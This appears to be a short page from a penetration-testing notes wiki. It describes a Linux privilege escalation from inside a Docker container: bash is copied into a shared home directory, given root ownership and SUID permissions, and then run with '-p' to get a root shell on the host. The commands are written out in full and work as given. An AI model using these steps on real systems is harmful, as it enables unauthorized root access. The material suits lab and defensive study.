---
icon: docker
---

# Docker Escape (SUID Permission Manipulation) - Linux Privilege Escalation

##Bash SUID from the Docker

Since in the Docker container we are root, we will copy the bash binary from the normal host of the machine into the home directory of `augustus`:

```
cp /bin/bash .
```

<figure><img src="../../.gitbook/assets/image (1301).png" alt="" width="556"><figcaption></figcaption></figure>

From the root of the Docker, we will allow the root group for this bash file and SUID permissions to run as root:

```bash
chown root:root bash
chmod 4777 bash
```

We return to the SSH and see:

`-rwsrwxrwx 1 root root 1234376 Oct 28 11:35 bash`

<figure><img src="../../.gitbook/assets/image (1302).png" alt=""><figcaption></figcaption></figure>

`./bash -p`
